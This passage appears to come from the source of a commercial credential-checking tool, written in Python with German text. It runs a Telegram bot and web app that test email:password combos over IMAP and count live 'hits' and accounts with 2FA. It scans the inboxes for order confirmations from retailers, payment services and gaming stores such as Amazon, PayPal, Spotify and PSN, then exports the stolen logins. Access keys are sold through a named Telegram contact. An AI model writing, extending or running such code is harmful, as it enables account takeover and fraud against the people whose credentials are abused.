    if data.startswith("disc:set:") and is_owner(user):
        parts = data.split(":")
        try:
            pid = parts[2]
            pct = float(parts[3])
        except Exception:
            return ("edit", "❌ Fehler", None)
        d = get_shop_discounts()
        if pct <= 0:
            d.pop(pid, None)
        else:
            d[pid] = pct
        set_shop_discounts(d)
        return bot_discount_edit(pid)

    # Rolle ändern
    if data.startswith("owner:rolemenu:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        return bot_role_menu(tg)

    if data.startswith("owner:setrole:") and is_owner(user):
        parts = data.split(":")
        try:
            tg = int(parts[2])
            role = parts[3]
        except Exception:
            return ("edit", "❌ Fehler", None)
        if role not in ("user", "admin"):
            return ("edit", "❌ Ungültige Rolle", None)
        with db() as c:
            c.execute("UPDATE users SET role=? WHERE tg_id=?", (role, tg))
        log_activity(None, tg, "role_change", "-> " + role)
        return ("edit", f"✅ Rolle TG {tg} → <b>{role}</b>",
                _kb([[_btn("👤 User ansehen", f"owner:user:{tg}")],
                     [_btn("← Owner-Menü", "owner:menu")]]))

    # Ban-Menü
    if data.startswith("owner:banmenu:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        u = get_user_by_tg(tg)
        if not u:
            return ("edit", "❌ User nicht gefunden", None)
        if u["banned"]:
            return ("edit", f"🚫 TG {tg} ist gebannt.\n\nEntbannen?",
                    _kb([[_btn("✅ Unban", f"owner:unban:{tg}")],
                         [_btn("← Zurück", f"owner:user:{tg}")]]))
        else:
            return ("edit", f"🚫 TG {tg} bannen?",
                    _kb([[_btn("✅ Ja, ban", f"owner:doban:{tg}")],
                         [_btn("❌ Abbrechen", f"owner:user:{tg}")]]))

    if data.startswith("owner:doban:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        with db() as c:
            c.execute("UPDATE users SET banned=1 WHERE tg_id=?", (tg,))
        log_activity(None, tg, "ban", "via bot")
        return ("edit", f"🚫 TG {tg} gebannt.",
                _kb([[_btn("← Zurück", f"owner:user:{tg}")]]))

    if data.startswith("owner:unban:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        with db() as c:
            c.execute("UPDATE users SET banned=0 WHERE tg_id=?", (tg,))
        log_activity(None, tg, "unban", "via bot")
        return ("edit", f"✅ TG {tg} entbannt.",
                _kb([[_btn("← Zurück", f"owner:user:{tg}")]]))

    # Alte Handler durchreichen
    return _ORIGINAL_BOT_CALLBACK_V3(token, chat_id, user, data, msg_id)

# --- Erweiterte Text-Funktion (für /stats) ---
_ORIGINAL_BOT_V3_HANDLER = bot_handle_command_v3

def bot_handle_command_v4(token, chat_id, user, text, msg_id=None):
    text = (text or "").strip()

    # /stats mit hübscher Anzeige
    if text == "/stats":
        with db() as c:
            jobs_total = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=?", (user["id"],)).fetchone()["c"]
            jobs_done = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=? AND status='done'", (user["id"],)).fetchone()["c"]
            jobs_running = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=? AND status='running'", (user["id"],)).fetchone()["c"]
            hits_total = c.execute("SELECT COUNT(*) c FROM hits WHERE user_id=?", (user["id"],)).fetchone()["c"]
            hits_alive = c.execute("SELECT COUNT(*) c FROM hits WHERE user_id=? AND alive=1", (user["id"],)).fetchone()["c"]
            hits_2fa = c.execute("SELECT COUNT(*) c FROM hits WHERE user_id=? AND has_2fa=1", (user["id"],)).fetchone()["c"]
        bal = int(float(user.get("balance") or 0))
        text_out = (f"📊 <b>Deine Statistiken</b>\n\n"
                    f"💰 Credits: <b>{bal:,}</b>\n\n"
                    f"<b>Jobs:</b>\n"
                    f"  ☰ Gesamt: <b>{jobs_total}</b>\n"
                    f"  ✅ Fertig: <b>{jobs_done}</b>\n"
                    f"  ▷ Laufend: <b>{jobs_running}</b>\n\n"
                    f"<b>Hits:</b>\n"
                    f"  🎯 Gesamt: <b>{hits_total}</b>\n"
                    f"  ✅ Alive: <b>{hits_alive}</b>\n"
                    f"  🔐 Mit 2FA: <b>{hits_2fa}</b>")
        return ("send", text_out, _kb([[_btn("← Hauptmenü", "menu:main")]]))

    return _ORIGINAL_BOT_V3_HANDLER(token, chat_id, user, text, msg_id)

# --- User-Detail-Menü erweitern (owner:user:X) ---
def bot_user_detail(tg_id):
    u = get_user_by_tg(tg_id)
    if not u:
        return ("edit", "❌ User nicht gefunden", _kb([[_btn("← Owner-Menü", "owner:menu")]]))
    name = u.get("display_name") or u.get("username") or f"TG {u['tg_id']}"
    banned_txt = "🚫 banned" if u["banned"] else "✅ aktiv"
    t = (f"👤 <b>{name}</b>\n\n"
         f"TG-ID: <code>{u['tg_id']}</code>\n"
         f"Rolle: <b>{u['role']}</b>\n"
         f"Balance: <b>{int(u['balance']):,}</b>\n"
         f"Hits: <b>{u.get('total_hits') or 0}</b>\n"
         f"Jobs: <b>{u.get('total_checks') or 0}</b>\n"
         f"Status: {banned_txt}")
    rows = [
        [_btn("💸 +10k", f"owner:addcr:{tg_id}:10000"),
         _btn("💸 +100k", f"owner:addcr:{tg_id}:100000")],
        [_btn("💸 +1M", f"owner:addcr:{tg_id}:1000000"),
         _btn("💸 -100k", f"owner:addcr:{tg_id}:-100000")],
        [_btn("🔑 Rolle ändern", f"owner:rolemenu:{tg_id}")],
        [_btn("🚫 Ban-Manager", f"owner:banmenu:{tg_id}")],
        [_btn("← Zurück", "owner:users")],
    ]
    return ("edit", t, _kb(rows))

_ORIGINAL_BOT_CALLBACK_V4 = bot_handle_callback_v4

def bot_handle_callback_v5(token, chat_id, user, data, msg_id):
    # User-Detail neu rendern
    if data.startswith("owner:user:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        return bot_user_detail(tg)

    return _ORIGINAL_BOT_CALLBACK_V4(token, chat_id, user, data, msg_id)

# --- Worker v4 mit erweiterten Handlern ---
def bot_polling_worker_v4(token):
    api = tg_api_for(token)
    if not api:
        return
    print(f"[bot-poll] v4 worker startet · {token[:10]}...")
    offset = None
    conflict_count = 0
    while True:
        try:
            url = api + "/getUpdates?timeout=25"
            if offset:
                url += f"&offset={offset}"
            with urllib.request.urlopen(url, timeout=30) as r:
                data = json.loads(r.read().decode())
            if not data.get("ok"):
                time.sleep(3)
                continue
            conflict_count = 0
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1

                doc = (upd.get("message") or {}).get("document")
                if doc:
                    # Datei-Handling bleibt im alten Worker (kopiert)
                    # Wir rufen den Original-File-Handler nicht direkt auf — 
                    # stattdessen reichen wir durch an v3 (kein File-Support, aber er wirft nichts)
                    pass

                msg = upd.get("message") or upd.get("edited_message")
                if msg and msg.get("text"):
                    chat = msg.get("chat") or {}
                    chat_id = chat.get("id")
                    text = msg.get("text") or ""
                    if not chat_id or not text:
                        continue
                    u = get_user_by_tg(chat_id) or get_or_create_user(chat_id, chat.get("username"),
                        (chat.get("first_name") or "") + " " + (chat.get("last_name") or ""))
                    if not u:
                        continue
                    result = bot_handle_command_v5(token, chat_id, u, text)
                    if result:
                        _, t, k = result
                        tg_send_message_kb(token, chat_id, t, k)
                    continue

                cb = upd.get("callback_query")
                if cb:
                    cb_id = cb.get("id")
                    cb_data = cb.get("data") or ""
                    cb_msg = cb.get("message") or {}
                    cb_chat = (cb_msg.get("chat") or {}).get("id")
                    cb_msg_id = cb_msg.get("message_id")
                    if not cb_chat:
                        continue
                    u = get_user_by_tg(cb_chat) or get_or_create_user(cb_chat)
                    if not u:
                        continue
                    result = bot_handle_callback_v5(token, cb_chat, u, cb_data, cb_msg_id)
                    if result:
                        action, t, k = result
                        if action == "edit" and cb_msg_id:
                            tg_edit_message(token, cb_chat, cb_msg_id, t, k)
                        else:
                            tg_send_message_kb(token, cb_chat, t, k)
                    tg_answer_callback(token, cb_id)
        except urllib.error.HTTPError as e:
            if e.code == 409:
                conflict_count += 1
                time.sleep(15)
            else:
                time.sleep(8)
        except Exception as e:
            print(f"[bot-poll v4] {token[:10]} error: {e}")
            time.sleep(8)



# ===================== CLEAN EXPORT (v20) =====================

def format_hits_clean(mode, hits):
    lines = []
    for h in hits:
        lines.append(f"{h['email']}:{h['password']}")
    return "\n".join(lines)

def send_hits_clean_to_telegram(job_id, user=None):
    j = get_job(job_id)
    if not j:
        return False, "Job nicht gefunden"
    if not user:
        with db() as c:
            r = c.execute("SELECT * FROM users WHERE id=?", (j["user_id"],)).fetchone()
            user = dict(r) if r else None
    if not user:
        return False, "User nicht gefunden"
    token = user_bot_token(user)
    if not token:
        return False, "Kein eigener Bot-Token konfiguriert"
    hits = get_job_hits(job_id)
    if not hits:
        return False, "Keine Hits in diesem Job"
    content = format_hits_clean(j["mode"], hits).encode("utf-8")
    fname = "clean_job%d_%s_%s.txt" % (job_id, j["mode"], datetime.utcnow().strftime("%Y%m%d_%H%M%S"))
    caption = "🧹 Clean Export · Job #%d · %s\n✅ %d Einträge (nur email:pass)" % (job_id, j["mode"], len(hits))
    r = tg_send_document(token, user["tg_id"], fname, content, caption)
    if r and r.get("ok"):
        return True, "Clean-Export an Telegram gesendet"
    return False, (r or {}).get("description", "Telegram-Fehler")

@app.route("/api/job/<int:jid>/send_telegram_clean", methods=["POST"])
@login_required
def api_job_send_telegram_clean(jid):
    u = current_user()
    j = get_job(jid)
    if not j or (j["user_id"] != u["id"] and u.get("role") not in ("owner", "admin")):
        return jsonify({"ok": False, "error": "Nicht gefunden"}), 404
    ok, msg = send_hits_clean_to_telegram(jid, u if j["user_id"] == u["id"] else None)
    return jsonify({"ok": ok, "message": msg})

@app.route("/api/my/hits/send_telegram_clean", methods=["POST"])
@login_required
def api_my_hits_send_telegram_clean():
    u = current_user()
    token = user_bot_token(u)
    if not token:
        return jsonify({"ok": False, "message": "Kein eigener Bot-Token gesetzt"}), 400
    hits = get_user_hits(u["id"], 5000)
    if not hits:
        return jsonify({"ok": False, "message": "Keine Hits"}), 400
    lines = []
    for h in hits:
        lines.append(f"{h['email']}:{h['password']}")
    content = "\n".join(lines).encode("utf-8")
    fname = "clean_all_%s_%s.txt" % (u["tg_id"], datetime.utcnow().strftime("%Y%m%d_%H%M%S"))
    caption = "🧹 Clean Export · Alle Hits\n✅ %d Einträge (nur email:pass)" % len(hits)
    r = tg_send_document(token, u["tg_id"], fname, content, caption)
    if r and r.get("ok"):
        return jsonify({"ok": True, "message": "Clean-Export gesendet"})
    return jsonify({"ok": False, "message": (r or {}).get("description", "Telegram-Fehler")}), 500



# ===================== NEUE MODES (v21) =====================


BREUNINGER_TARGETS = ("breuninger.com", "no-reply@breuninger.com", "newsletter@breuninger.com", "service@breuninger.com")
MEDIAMARKT_TARGETS = ("mediamarkt.de", "mediamarkt.com", "no-reply@mediamarkt.de", "newsletter@mediamarkt.de", "service@mediamarkt.de")
SATURN_TARGETS = ("saturn.de", "no-reply@saturn.de", "service@saturn.de", "newsletter@saturn.de")
DISNEYPLUS_TARGETS = ("disneyplus.com", "disney.de", "no-reply@disneyplus.com", "disneyplus@mail.disney.com")
SPOTIFY_TARGETS = ("spotify.com", "no-reply@spotify.com", "info@spotify.com", "support@spotify.com")
HELLOFRESH_TARGETS = ("hellofresh.de", "hellofresh.com", "no-reply@hellofresh.de", "info@hellofresh.de", "newsletter@hellofresh.de")
ABOUTYOU_TARGETS = ("aboutyou.de", "aboutyou.com", "no-reply@aboutyou.de", "service@aboutyou.de", "newsletter@aboutyou.de")
BURGERKING_TARGETS = ("burgerking.de", "burgerking.com", "noreply@burgerking.de", "no-reply@burgerking.de", "service@burgerking.de")

def check_breuninger(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, BREUNINGER_TARGETS,
        ["breuninger", "bestellung", "order", "auftrag", "versand", "rechnung"], "breuninger")

def check_mediamarkt(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, MEDIAMARKT_TARGETS,
        ["mediamarkt", "bestellung", "order", "auftrag", "rechnung", "versand"], "mediamarkt")

def check_saturn(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, SATURN_TARGETS,
        ["saturn", "bestellung", "order", "auftrag", "rechnung", "versand"], "saturn")

def check_disneyplus(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, DISNEYPLUS_TARGETS,
        ["disney", "abo", "subscription", "rechnung", "invoice", "payment", "zahlung"], "disneyplus")

def check_spotify(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, SPOTIFY_TARGETS,
        ["spotify", "abo", "premium", "rechnung", "invoice", "payment", "zahlung"], "spotify")

def check_hellofresh(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, HELLOFRESH_TARGETS,
        ["hellofresh", "bestellung", "order", "box", "lieferung", "rechnung"], "hellofresh")

def check_aboutyou(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, ABOUTYOU_TARGETS,
        ["aboutyou", "bestellung", "order", "auftrag", "versand", "rechnung"], "aboutyou")

def check_burgerking(imap, e, p, h, cb):
    return _generic_order_check(imap, e, p, h, cb, BURGERKING_TARGETS,
        ["burgerking", "burger king", "bestellung", "order", "auftrag", "rechnung"], "burgerking")



# ===================== LOGIN KEYS SYSTEM (v21) =====================

ALLOWED_USERS_DEFAULT = [8517104773, 8545832267, 8968066609, 8926343236,
                         7939145435, 8564959753, 8430488552]

def generate_login_key():
    return "CHK-" + secrets.token_hex(6).upper()

def create_login_key(created_by, note=""):
    key = generate_login_key()
    now = datetime.utcnow().isoformat()
    with db() as c:
        while c.execute("SELECT id FROM login_keys WHERE key=?", (key,)).fetchone():
            key = generate_login_key()
        cur = c.execute("""INSERT INTO login_keys
            (key, created_by, created_at, note, redeemed_by_tg_id, redeemed_at)
            VALUES(?,?,?,?,NULL,NULL)""",
            (key, created_by, now, note or ""))
        return {"id": cur.lastrowid, "key": key, "note": note or ""}

def list_login_keys():
    with db() as c:
        rows = c.execute("""SELECT id, key, created_by, created_at, note,
                                   redeemed_by_tg_id, redeemed_at
                            FROM login_keys ORDER BY id DESC""").fetchall()
        return [dict(r) for r in rows]

def delete_login_key(key_id):
    with db() as c:
        cur = c.execute("DELETE FROM login_keys WHERE id=?", (key_id,))
        return cur.rowcount > 0

def get_login_key(key):
    key = (key or "").strip().upper()
    with db() as c:
        r = c.execute("SELECT * FROM login_keys WHERE key=?", (key,)).fetchone()
        return dict(r) if r else None

def redeem_login_key(key, tg_id):
    key = (key or "").strip().upper()
    if not key:
        return False, "Kein Key eingegeben"
    row = get_login_key(key)
    if not row:
        return False, "Ungueltiger Key"
    if row["redeemed_by_tg_id"] is None:
        with db() as c:
            c.execute("UPDATE login_keys SET redeemed_by_tg_id=?, redeemed_at=? WHERE id=?",
                      (tg_id, datetime.utcnow().isoformat(), row["id"]))
        add_allowed_user(tg_id, row["created_by"], note="via key " + key[:12])
        return True, "eingeloest"
    if int(row["redeemed_by_tg_id"]) == int(tg_id):
        return True, "already_own"
    return False, "Bereits vergeben an andere TG-ID"

def is_user_allowed(tg_id):
    try:
        tg_id = int(tg_id)
    except Exception:
        return False
    if tg_id == OWNER_TG_ID:
        return True
    with db() as c:
        r = c.execute("SELECT id FROM allowed_users WHERE tg_id=?", (tg_id,)).fetchone()
        return r is not None

def add_allowed_user(tg_id, added_by=None, note=""):
    try:
        tg_id = int(tg_id)
    except Exception:
        return False
    now = datetime.utcnow().isoformat()
    with db() as c:
        r = c.execute("SELECT id FROM allowed_users WHERE tg_id=?", (tg_id,)).fetchone()
        if r:
            return False
        c.execute("""INSERT INTO allowed_users(tg_id, added_by, added_at, note)
                     VALUES(?,?,?,?)""", (tg_id, added_by or 0, now, note or ""))
        return True

def remove_allowed_user(tg_id):
    try:
        tg_id = int(tg_id)
    except Exception:
        return False
    if tg_id == OWNER_TG_ID:
        return False
    with db() as c:
        cur = c.execute("DELETE FROM allowed_users WHERE tg_id=?", (tg_id,))
        return cur.rowcount > 0

def list_allowed_users():
    with db() as c:
        rows = c.execute("""SELECT id, tg_id, added_by, added_at, note
                            FROM allowed_users ORDER BY id DESC""").fetchall()
        return [dict(r) for r in rows]



# ===================== LOGIN KEYS BOT (v21) =====================

_ORIGINAL_BOT_V4_HANDLER = bot_handle_command_v4

def bot_handle_command_v5(token, chat_id, user, text, msg_id=None):
    text = (text or "").strip()
    tg_id = user.get("tg_id") if user else chat_id

    # Owner-Ausnahme
    is_owner_user = False
    try:
        is_owner_user = (int(tg_id) == OWNER_TG_ID)
    except Exception:
        pass

    # /login <key>
    if text.lower().startswith("/login"):
        parts = text.split(None, 1)
        if len(parts) < 2 or not parts[1].strip():
            return ("send",
                    "\u26a0 Nutzung: <code>/login CHK-XXXXXXXXXXXX</code>", None)
        key = parts[1].strip().upper()
        ok, msg = redeem_login_key(key, tg_id)
        if ok and msg == "eingeloest":
            return ("send",
                "\u2705 <b>Willkommen!</b>\n\n"
                "Dein Key wurde erfolgreich eingel\u00f6st.\n"
                "Du kannst den Checker jetzt per Telegram nutzen.\n\n"
                "Schreib /menu um zu starten.", None)
        if ok and msg == "already_own":
            return ("send",
                "\u2139 Du hast diesen Key bereits eingel\u00f6st.\nSchreib /menu zum Starten.", None)
        return ("send",
            "\u274c <b>Key ung\u00fcltig</b>\n\n"
            "Der Key <code>" + key + "</code> ist ung\u00fcltig oder bereits vergeben.\n\n"
            "Owner f\u00fcr Kauf anschreiben: <b>@verkaufer119</b>", None)

    # /newkey (Owner)
    if text.lower().startswith("/newkey") and is_owner_user:
        parts = text.split(None, 1)
        note = parts[1].strip() if len(parts) > 1 else ""
        result = create_login_key(OWNER_TG_ID, note)
        return ("send",
            "\U0001f511 <b>Neuer Key erstellt</b>\n\n"
            "Key: <code>" + result["key"] + "</code>\n"
            + ("Notiz: " + note + "\n" if note else "")
            + "\nSchicke diesen Key an den K\u00e4ufer.\n"
            "Er l\u00f6st ihn ein mit: <code>/login " + result["key"] + "</code>", None)

    # Pruefen ob User zugelassen ist
    if is_owner_user or is_user_allowed(tg_id):
        return _ORIGINAL_BOT_V4_HANDLER(token, chat_id, user, text, msg_id)

    # Nicht zugelassen -> Ablehnung
    return ("send",
        "\U0001f512 <b>Kein Zugang zum Checker</b>\n\n"
        "Du hast noch keinen g\u00fcltigen Zugang.\n\n"
        "Owner f\u00fcr Kauf anschreiben: <b>@verkaufer119</b>\n\n"
        "Falls du bereits einen Key hast:\n"
        "<code>/login DEIN-KEY</code>", None)



# ===================== ORDER ERKENNUNG (v23) =====================

ORDER_LABELS = {
    "payback": "Punkte",
    "lieferando": "Bestellungen",
    "rewe": "Bonus",
    "zalando": "Bestellungen",
    "zalando_lounge": "Bestellungen",
    "wolt": "Bestellungen",
    "amazon": "Bestellungen",
    "otto": "Bestellungen",
    "paypal": "Transaktionen",
    "netflix": "Rechnungen",
    "douglas": "Bestellungen",
    "psn": "Kaeufe",
    "emmy": "Fahrten",
    "uber": "Fahrten",
    "picnic": "Bestellungen",
    "flaschenpost": "Bestellungen",
    "thalia": "Bestellungen",
    "lotto24": "Tickets",
    "temu": "Bestellungen",
    "airbnb": "Buchungen",
    "eventim": "Tickets",
    "tiktok_shop": "Bestellungen",
    "shein": "Bestellungen",
    "mcdonalds": "Bestellungen",
    "aliexpress": "Bestellungen",
    "snapchat": "Logins",
    "fashionette": "Bestellungen",
    "garena": "Kaeufe",
    "pubg": "Kaeufe",
    "lime": "Fahrten",
    "check24": "Vergleiche",
    "sixt": "Mietwagen",
    "miles": "Fahrten",
    "freenow": "Fahrten",
    "takeaway": "Bestellungen",
    "deliveroo": "Bestellungen",
    "cooltra": "Fahrten",
    "booking": "Buchungen",
    "bahnbonus": "Punkte",
    "hm": "Bestellungen",
    "lidl": "Bestellungen",
    "peek_cloppenburg": "Bestellungen",
    "breuninger": "Bestellungen",
    "mediamarkt": "Bestellungen",
    "saturn": "Bestellungen",
    "disneyplus": "Rechnungen",
    "spotify": "Rechnungen",
    "hellofresh": "Boxen",
    "aboutyou": "Bestellungen",
    "burgerking": "Bestellungen",
}

# Bestellbestaetigungs-Signale (sehr streng)
ORDER_CONFIRM_PATTERNS = [
    r"vielen\s+dank\s+fuer\s+(deine|ihre)\s+bestellung",
    r"vielen\s+dank\s+f.r\s+(deine|ihre)\s+bestellung",
    r"danke\s+fuer\s+(deine|ihre)\s+bestellung",
    r"bestellbest(ae|a)tigung",
    r"bestellbest(ä|a)tigung",
    r"order\s+confirmation",
    r"thank\s+you\s+for\s+your\s+order",
    r"wir\s+haben\s+(deine|ihre)\s+bestellung\s+erhalten",
    r"wir\s+haben\s+deine\s+bestellung",
    r"deine\s+bestellung\s+ist\s+eingegangen",
    r"ihre\s+bestellung\s+ist\s+eingegangen",
    r"bestellnummer",
    r"auftragsnummer",
    r"order\s+number",
    r"order\s*#",
    r"bestell-?nr",
    r"auftrags-?nr",
    r"rechnungsnummer",
    r"invoice\s+number",
    r"deine\s+bestellung\s+wurde",
    r"ihre\s+bestellung\s+wurde",
    r"your\s+order\s+has\s+been",
    r"deine\s+fahrt",
    r"ihre\s+fahrt",
    r"your\s+trip",
    r"your\s+ride",
    r"fahrt\s+beendet",
    r"fahrt\s+abgeschlossen",
    r"trip\s+completed",
    r"ride\s+completed",
    r"zahlung\s+erhalten",
    r"zahlung\s+erfolgreich",
    r"payment\s+received",
    r"payment\s+successful",
]

# Werbe-Ausschluesse (diese Woerter killen jeden Order-Match)
ORDER_EXCLUDE_PATTERNS = [
    r"newsletter",
    r"jetzt\s+bestellen\s+und",
    r"jetzt\s+kaufen\s+und",
    r"\d+\s*%\s*(rabatt|sparen|gutschein)",
    r"nur\s+fuer\s+kurze\s+zeit",
    r"nur\s+f.r\s+kurze\s+zeit",
    r"exklusiv\s+fuer\s+dich",
    r"angebot\s+des\s+tages",
    r"black\s+friday",
    r"cyber\s+monday",
    r"advent\s+angebot",
    r"storniert",
    r"stornierung",
    r"cancelled",
    r"cancellation",
    r"abbestellt",
    r"retoure",
    r"ruecksendung",
    r"r.cksendung",
    r"widerruf",
    r"erstattung",
    r"refund",
]

def is_real_order(subject, body, mode=""):
    """Sehr strenge Order-Erkennung. Gibt True nur bei echter Bestellung."""
    if not subject and not body:
        return False
    # Text saeubern
    t = ((subject or "") + " " + (body or "")).lower()
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"\s+", " ", t)
    if not t:
        return False
    # 1) Werbe-Ausschluss (wenn einer matcht -> NICHT Order)
    for p in ORDER_EXCLUDE_PATTERNS:
        if re.search(p, t, re.I):
            return False
    # 2) Bestell-Bestaetigung (mindestens einer MUSS matchen)
    for p in ORDER_CONFIRM_PATTERNS:
        if re.search(p, t, re.I):
            return True
    return False

def get_order_label(mode):
    return ORDER_LABELS.get(mode, "Orders")



# ===================== GAMING CHECKER (v24) =====================

# Mehrsprachige Kauf-Bestaetigungen (PSN, Xbox, Nintendo, Steam, etc.)
GAMING_ORDER_PATTERNS = [
    # Deutsch
    r"vielen\s+dank\s+fuer\s+(deinen|deine|ihren|ihre)\s+(einkauf|kauf|bestellung)",
    r"danke\s+fuer\s+(deinen|deine|ihren|ihre)\s+(einkauf|kauf|bestellung)",
    r"dein\s+(einkauf|kauf)\s+(war|ist)\s+erfolgreich",
    r"ihr\s+(einkauf|kauf)\s+(war|ist)\s+erfolgreich",
    r"kauf(bestaetigung|bestatigung|bestätigung)",
    r"bestellbestaetigung",
    r"bestellbest(ae|a)tigung",
    r"wir\s+haben\s+(deine|ihre)\s+bestellung\s+erhalten",
    r"deine\s+bestellung\s+ist\s+eingegangen",
    r"transaktion\s+abgeschlossen",
    r"zahlung\s+(erfolgreich|erhalten|bestaetigt|bestatigt)",
    # Englisch
    r"thank\s+you\s+for\s+(your|the)\s+(purchase|order|transaction)",
    r"your\s+(purchase|order)\s+(was|is|has\s+been)\s+(successful|complete|confirmed|placed)",
    r"order\s+confirmation",
    r"purchase\s+confirmation",
    r"order\s+number",
    r"order\s*#\s*[a-z0-9]",
    r"transaction\s+(complete|successful|confirmed)",
    r"payment\s+(received|successful|confirmed)",
    r"receipt\s+for\s+your",
    # Franzoesisch
    r"merci\s+pour\s+(votre|ton)\s+(achat|commande)",
    r"votre\s+(achat|commande)\s+(a|est)\s+(ete|été|confirme|confirmé)",
    r"confirmation\s+de\s+(commande|paiement)",
    r"numero\s+de\s+commande",
    # Spanisch
    r"gracias\s+por\s+(tu|su)\s+(compra|pedido)",
    r"(tu|su)\s+(compra|pedido)\s+(ha|fue)\s+(sido\s+)?(completado|confirmado|realizado)",
    r"confirmacion\s+de\s+(pedido|compra|pago)",
    r"numero\s+de\s+pedido",
    # Italienisch
    r"grazie\s+per\s+(il\s+tuo|il\s+suo|il\s+vostro)\s+(acquisto|ordine)",
    r"(il\s+tuo|il\s+suo|il\s+vostro)\s+(acquisto|ordine)\s+(e|è)\s+(stato\s+)?(completato|confermato)",
    r"conferma\s+(dell[' ]?ordine|di\s+pagamento)",
    r"numero\s+(dell[' ]?ordine|ordine)",
    # Russisch (PSN RU)
    r"spasibo\s+za\s+(pokupku|zakaz)",
    r"podtverzhdenie\s+zakaza",
    # allgemeine Gaming-Begriffe
    r"receipt",
    r"beleg",
    r"fatura",
    r"facture",
    r"fattura",
    r"recibo",
]

# Ausschluesse - Werbung, Newsletter, Storno
GAMING_EXCLUDE_PATTERNS = [
    # Werbung / Newsletter / Produkt-Ankuendigungen
    r"upgrade\s+your\s+gaming",
    r"bravia",
    r"jetzt\s+entdecken",
    r"jetzt\s+shoppen",
    r"neu\s+im\s+store",
    r"neuheit",
    r"preis\s*[-]?hit",
    r"nur\s+heute",
    r"top\s+angebot",
    r"top\s+deals?",
    r"spare\s+bis\s+zu",
    r"angebot\s+sichern",
    r"ausgewaehlte",
    r"ausgewählte",
    r"empfehlung\s+fuer",
    r"empfehlung\s+für",
    r"diese\s+woche",
    r"diesen\s+monat",
    r"newsletter\s+abmelden",
    r"vom\s+newsletter\s+abmelden",
    r"abbestellen\s+klicken",
    r"abmelden\s+klicken",
    r"unsubscribe",
    r"wenn\s+du\s+keine",
    r"wenn\s+sie\s+keine",
    # Kauf-Bezogene aber KEINE Kaeufe
    r"warenkorb.*noch",
    r"dein\s+warenkorb\s+ist\s+leer",
    r"abgelaufen",
    r"wishlist",
    r"merkliste",
    r"in\s+den\s+warenkorb",
    r"jetzt\s+kaufen",
    r"jetzt\s+bestellen",
    r"kaufen\s+jetzt",
    r"zur\s+kasse",
    r"zahlen\s+sie\s+jetzt",
    r"jetzt\s+bezahlen",
    r"fortsetzen",

    r"newsletter",
    r"jetzt\s+kaufen\s+und",
    r"nur\s+fuer\s+kurze\s+zeit",
    r"black\s+friday",
    r"cyber\s+monday",
    r"angebot\s+des\s+tages",
    r"exklusiv\s+fuer\s+dich",
    r"storniert",
    r"stornierung",
    r"cancelled",
    r"cancellation",
    r"abbestellt",
    r"retoure",
    r"ruecksendung",
    r"widerruf",
    r"erstattung",
    r"refund",
    r"refunded",
    r"verlaengert\s+automatisch",
    r"verlängert\s+automatisch",
    r"auto[-\s]?renew",
    r"subscription\s+renewed",
    r"abo\s+verlaengert",
]

# Spiel-/Produkt-Namen
GAMING_PRODUCT_PATTERNS = [
    r"(?:product|item|artikel|produkt|produit|producto|prodotto|titolo|title|nome)[\s:]+([^\n\r]{3,120})",
    r"(?:game|spiel|jeu|juego|gioco|titel|title)[\s:]+([^\n\r]{3,120})",
    r"(?:content|inhalt|contenu|contenido|contenuto)[\s:]+([^\n\r]{3,120})",
]

# Zahlungsarten (mehrsprachig)
GAMING_PAYMENT_PATTERNS = [
    (r"\b(kreditkarte|credit\s+card|carte\s+de\s+cr[eé]dit|tarjeta\s+de\s+cr[eé]dito|carta\s+di\s+credito)\b", "Kreditkarte"),
    (r"\bpaypal\b", "PayPal"),
    (r"\b(wallet|guthaben|portefeuille|monedero|portafoglio)\b", "Wallet"),
    (r"\b(playstation\s+store\s+credit|psn\s+card|psn\s+guthaben)\b", "PSN Credit"),
    (r"\b(playstation\s+plus|ps\s+plus)\b", "PS Plus"),
    (r"\b(playstation\s+now)\b", "PS Now"),
    (r"\b(xbox\s+live|xbox\s+game\s+pass)\b", "Xbox Live"),
    (r"\b(nintendo\s+eshop|eshop\s+card)\b", "eShop"),
    (r"\bsteam\s+wallet\b", "Steam Wallet"),
    (r"\b(google\s+play|apple\s+pay|itunes)\b", "Mobile Payment"),
    (r"\b(sofort|klarna)\b", "Klarna"),
    (r"\b(sepa|lastschrift|bankeinzug|direct\s+debit)\b", "SEPA"),
    (r"\b(bitcoin|btc|ethereum|eth|crypto)\b", "Krypto"),
]

# Preise (mehrsprachig)
GAMING_PRICE_PATTERNS = [
    r"(?:total|gesamt|montant|importe|totale|summe|betrag|amount)[\s:]*([0-9]{1,5}[.,][0-9]{2})\s*(?:eur|€|euro)",
    r"([0-9]{1,5}[.,][0-9]{2})\s*(?:eur|€|euro)",
]

def _gaming_find_product(text):
    if not text:
        return ""
    t = re.sub(r"<[^>]+>", " ", text)
    t = re.sub(r"\s+", " ", t)
    for pat in GAMING_PRODUCT_PATTERNS:
        m = re.search(pat, t, re.I)
        if m:
            name = m.group(1).strip()
            if 2 < len(name) < 120:
                return name
    return ""

def _gaming_find_payment(text):
    if not text:
        return ""
    t = re.sub(r"<[^>]+>", " ", text)
    t = re.sub(r"\s+", " ", t).lower()
    for pat, label in GAMING_PAYMENT_PATTERNS:
        if re.search(pat, t, re.I):
            return label
    return ""

def _gaming_find_price(text):
    if not text:
        return 0.0
    t = re.sub(r"<[^>]+>", " ", text)
    t = re.sub(r"\s+", " ", t)
